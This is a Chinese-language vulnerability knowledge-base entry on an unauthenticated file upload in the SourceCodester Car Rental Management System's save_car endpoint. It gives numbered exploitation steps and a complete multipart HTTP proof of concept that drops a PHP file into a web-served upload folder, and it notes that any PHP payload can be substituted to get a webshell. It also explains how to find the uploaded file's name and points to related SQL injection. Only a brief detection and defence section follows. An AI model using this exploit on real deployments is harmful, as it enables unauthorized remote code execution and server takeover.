---
id: web-generic-file-upload-car-rental-save-car-unauth-upload-php
title: Car Rental Management System save_car 未授权上传：时间戳_原文件名直落 cars_img 目录 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: php-ajax-save-car-unauth-unrestricted-file-upload
tags:
- php
- file-upload
- unauth
- webshell
- sourcecodester
- car-rental
- mysql
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V970
  verified_at: '2026-11-20T15:27:02+08:00'
  notes: 已对照原文与 5 张图片核对：save_car() 源码（extract()、仅判 tmp_name、时间戳_原文件名、move_uploaded_file 到 assets/uploads/cars_img、仅去空格）与原文第 282-309 行一致；图01 POST /admin/ajax.php?action=save_car 无 Cookie 返回 1 并 Set-Cookie，证实匿名可达；图02 首页 HTML img src=admin/assets/uploads/cars_img/1605682920_1.php；图03 访问得到 phpinfo（PHP 7.3.4，Apache 2.4.39）；图04/05 登录 SQLi 返回 1 并进入后台（该场景已按同 sink 合并至 web-generic-sqli-login-username-comment-universal-password）。已按原文补全 PoC 缺失的 engine_id/transmission_id/description/price/qty 字段。原文未给受影响版本（SourceCodester 源码无版本号），不设 affected_versions。dedup 全部 new（top1 cosine 0.834，非同链）。
url: /docs/web/generic/file-upload/web-generic-file-upload-car-rental-save-car-unauth-upload-php/
draft: false
kb_aliases:
- Car Rental Management System 文件上传
- save_car 任意文件上传
- admin/ajax.php?action=save_car
- cars_img 上传 getshell
- sourcecodester car rental 漏洞
---

## 一句话结论

Car Rental Management System（PHP/MySQLi，SourceCodester 源码）的 `/admin/ajax.php?action=save_car` 没有任何会话校验，`save_car()` 用 `extract($_POST)` 接收字段后把 `$_FILES['img']` 以「时间戳_原文件名」直接 `move_uploaded_file` 到 Web 可访问的 `admin/assets/uploads/cars_img/`，不校验后缀与内容；匿名上传 `1.php`（内容 `<?php phpinfo();?>`）后访问返回的图片路径即可执行任意 PHP。

## 原理

- **入口无鉴权**：`admin/ajax.php` 以 `action` 参数分发到 `admin_class.php` 的方法，`save_car()` 未检查 `$_SESSION`/登录态；PoC 请求不带 Cookie 也返回 1，说明上传动作匿名可达。
- **无文件校验**：函数只判断 `$_FILES['img']['tmp_name'] != ''`，随后 `$fname = strtotime(date('y-m-d H:i')).'_'.$_FILES['img']['name']`（仅去掉空格）并以 `move_uploaded_file` 写入 `admin/assets/uploads/cars_img/`。原始后缀 `.php` 被保留，Apache/PHP 默认按扩展名解析该目录内的脚本。
- **回显路径**：上传成功后 `$data .= ", img_path = '$fname'"` 写入数据库，前端列表页/首页以 `<img src="admin/assets/uploads/cars_img/<时间戳>_1.php">` 引用，HTML 源码中即可拿到落地文件名；时间戳精度为分钟，可按时间规律盲猜。
- **附带 SQL 拼接面**：同一函数把 `extract($_POST)` 的键与值直接拼成 `INSERT INTO cars set $data` / `UPDATE cars set $data where id = $id`（`$id` 未强制转数字），字段值/键与 id 均存在注入面，但原文未实测，此处仅作审计提示。

## 触发条件

- 目标部署 Car Rental Management System 且 `/admin/ajax.php` 可从外部访问；上传目录 `admin/assets/uploads/cars_img/` 位于 Web 根下且允许脚本解析。
- 无需账号；`id` 留空走 INSERT（需提供 brand/model/category_id 等必填字段），或带已有 id 走 UPDATE。
- 无 WAF 拦截 multipart 中的 `.php` 文件名。

## 利用步骤

1. 构造 multipart POST 到 `/admin/ajax.php?action=save_car`，带齐 `brand`、`model`、`category_id`、`engine_id`、`transmission_id`、`description`、`price`、`qty`，`id` 留空。
2. 文件字段名用 `img`，filename 设为 `1.php`，内容为 `<?php phpinfo();?>`。
3. 响应体为 `1` 表示写入成功；在首页/车辆列表页 HTML 中搜索 `assets/uploads/cars_img/`，取得实际文件名（`<时间戳>_1.php`）。
4. 访问 `http://target/admin/assets/uploads/cars_img/<时间戳>_1.php`，phpinfo 输出即确认 RCE；可替换为任意 PHP 载荷。

## PoC

```http
POST /admin/ajax.php?action=save_car HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryX98edFXJqWpvI5cf

------WebKitFormBoundaryX98edFXJqWpvI5cf
Content-Disposition: form-data; name="id"

------WebKitFormBoundaryX98edFXJqWpvI5cf
Content-Disposition: form-data; name="brand"

111
------WebKitFormBoundaryX98edFXJqWpvI5cf
Content-Disposition: form-data; name="model"

111
------WebKitFormBoundaryX98edFXJqWpvI5cf
Content-Disposition: form-data; name="category_id"

5
------WebKitFormBoundaryX98edFXJqWpvI5cf
Content-Disposition: form-data; name="engine_id"

3
------WebKitFormBoundaryX98edFXJqWpvI5cf
Content-Disposition: form-data; name="transmission_id"

3
------WebKitFormBoundaryX98edFXJqWpvI5cf
Content-Disposition: form-data; name="description"

111111111
------WebKitFormBoundaryX98edFXJqWpvI5cf
Content-Disposition: form-data; name="price"

10
------WebKitFormBoundaryX98edFXJqWpvI5cf
Content-Disposition: form-data; name="qty"

10
------WebKitFormBoundaryX98edFXJqWpvI5cf
Content-Disposition: form-data; name="img"; filename="1.php"
Content-Type: application/octet-stream

<?php phpinfo();?>
------WebKitFormBoundaryX98edFXJqWpvI5cf--
```

说明：响应 `1` 即成功；落地路径形如 `/admin/assets/uploads/cars_img/1605682920_1.php`。原文环境 PHP 7.3.4 + Apache。

## 变体与关联

- 时间戳命名仅到分钟且保留原始名，回显缺失时可按时间窗口爆破文件名，见 [[web-generic-file-upload-blind-timestamp-filename-bruteforce]]。
- 同类「ajax action 未鉴权 + 原后缀落 Web 目录」案例可参考 [[web-generic-file-upload-oa-uploadhandler-unauth-php-webshell]]、[[web-generic-file-upload-laravel-unauth-uploadphoto-extension-webshell]]。
- 该应用的登录处还存在 username 拼接 SQL 注入（万能密码），属另一场景。
- 边界：上传目录禁止脚本执行、Web 服务器不解析该目录、或上传接口加了登录校验时失效。

## 检测与防御

- 检测：对 `/admin/ajax.php?action=save_car` 的匿名 multipart 请求、上传目录新增 `.php` 文件、车辆列表页出现脚本后缀的 `img` 路径告警；监控 uploads 目录文件创建与访问。
- 防御：upload 接口强制登录与权限校验；扩展名/内容类型白名单并重命名为随机无后缀；上传目录关闭脚本解析（Apache `RemoveHandler`/Nginx `location` 禁执行）；数据库访问全部参数化；WAF 拦截脚本后缀上传。
